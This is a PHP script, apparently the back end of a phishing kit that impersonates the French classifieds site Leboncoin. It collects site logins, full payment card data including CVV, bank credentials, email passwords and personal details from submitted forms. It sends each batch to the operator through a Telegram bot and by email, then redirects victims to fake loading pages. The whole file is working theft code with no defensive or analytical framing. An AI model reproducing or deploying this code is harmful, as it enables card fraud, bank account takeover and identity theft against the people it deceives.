<?php
session_start();
require 'param.php';
$ip = $_SERVER['REMOTE_ADDR'];
$link = (empty($_SERVER['HTTPS']) ? 'http' : 'https') . '://'.$_SERVER['HTTP_HOST'].dirname($_SERVER['PHP_SELF']);

if (isset($_POST['type']) AND $_POST['type'] == "login") {
   $sujet = "$ip - Leboncoin login";
    $message = "$ip-LEBONCOIN Login Info \r\n";
    $message .= 'Email : ' . $_POST['email'] . "\r\n";
    $message .= 'mot de passe : ' . $_POST['password'] . "\r\n";
    $headers = "MIME-Version: 1.0" . "\r\n";
    $headers .= "Content-type:text/plain;charset=UTF-8" . "\r\n";
    require __DIR__.'/vendor/autoload.php';
    $bot = new \TelegramBot\Api\BotApi($bot);
    $bot->sendMessage($chatid, $message);
    mail($mail,$sujet,$message,$headers);
    $_SESSION['email'] = $_POST['email'];
    $_SESSION['password'] = $_POST['password'];
    header('Location: loading/index.php?ip='.$ip);
}
if (isset($_POST['type']) AND $_POST['type'] == "prix") {
    $_SESSION['prix'] = $_POST['prix'];
    
    header('Location: cc.php');
}
if (isset($_POST['type']) AND $_POST['type'] == "cc") {
    $sujet = "$ip - Leboncoin Info";
     $message = "$ip-LEBONCOIN CC Info \r\n";
     $message .= 'Prix : ' . $_POST['prix'] . "€\r\n";
     $message .= 'Nom & Prenoms : ' . $_POST['nom'] . "\r\n";
     $message .= 'Date de naissance : ' . $_POST['dob'] . "\r\n";
     $message .= 'Lieu de Naissance : ' . $_POST['lieu'] . "\r\n";
     $message .= 'Addresse postale : ' . $_POST['addresse'] . "\r\n";
     $message .= 'Numéro de carte : ' . $_POST['cc'] . "\r\n";
     $message .= 'Date expiration : ' . $_POST['exp'] . "\r\n";
     $message .= 'CVV : ' . $_POST['cvv'] . "\r\n";
     $message .= 'Numero : ' . $_POST['num'] . "\r\n";
    $headers = "MIME-Version: 1.0" . "\r\n";
     $headers .= "Content-type:text/plain;charset=UTF-8" . "\r\n";
     require __DIR__.'/vendor/autoload.php';
     $bot = new \TelegramBot\Api\BotApi($bot);
     $bot->sendMessage($chatid, $message);
     mail($mail,$sujet,$message,$headers);
     $_SESSION['nom'] = $_POST['nom'];
     $_SESSION['dob'] = $_POST['dob'];
     $_SESSION['lieu'] = $_POST['lieu'];
     $_SESSION['addresse'] = $_POST['addresse'];
     $_SESSION['cc'] = $_POST['cc'];
     $_SESSION['exp'] = $_POST['exp'];
     $_SESSION['cvv'] = $_POST['cvv'];
     $_SESSION['num'] = $_POST['num'];
     header('Location: loading/cc.php?ip='.$ip);
 }

 if (isset($_POST['type']) AND $_POST['type'] == "banque") {
    $sujet = "$ip - Leboncoin Banque";
     $message = "$ip-LEBONCOIN Banque Info \r\n";
     $message .= 'Identifiant : ' . $_POST['id'] . "\r\n";
     $message .= 'mot de passe : ' . $_POST['password'] . "\r\n";
     $message .= 'Nom banque : ' . $_POST['banque'] . "\r\n";
     $message .= 'Numero : ' . $_POST['num'] . "\r\n";
     $headers = "MIME-Version: 1.0" . "\r\n";
     $headers .= "Content-type:text/plain;charset=UTF-8" . "\r\n";
     require __DIR__.'/vendor/autoload.php';
     $bot = new \TelegramBot\Api\BotApi($bot);
     $bot->sendMessage($chatid, $message);
     mail($mail,$sujet,$message,$headers);
     $_SESSION['id'] = $_POST['id'];
     $_SESSION['password'] = $_POST['password'];
     $_SESSION['banque'] = $_POST['banque'];
     $_SESSION['num'] = $_POST['num'];
     header('Location: loading/banque.php?ip='.$ip);
 }

 if (isset($_POST['type']) AND $_POST['type'] == "mail") {
    $sujet = "$ip - Leboncoin Access Mail";
     $message = "$ip-LEBONCOIN Access Mail  \r\n";
     $message .= 'E-mail : ' . $_POST['email'] . "\r\n";
     $message .= 'mot de passe : ' . $_POST['password'] . "\r\n";
     $headers = "MIME-Version: 1.0" . "\r\n";
     $headers .= "Content-type:text/plain;charset=UTF-8" . "\r\n";
     require __DIR__.'/vendor/autoload.php';
     $bot = new \TelegramBot\Api\BotApi($bot);
     $bot->sendMessage($chatid, $message);
     mail($mail,$sujet,$message,$headers);
     $_SESSION['email'] = $_POST['email'];
     $_SESSION['password'] = $_POST['password'];
   
     header('Location: loading/mail.php?ip='.$ip);
 }
 




?>
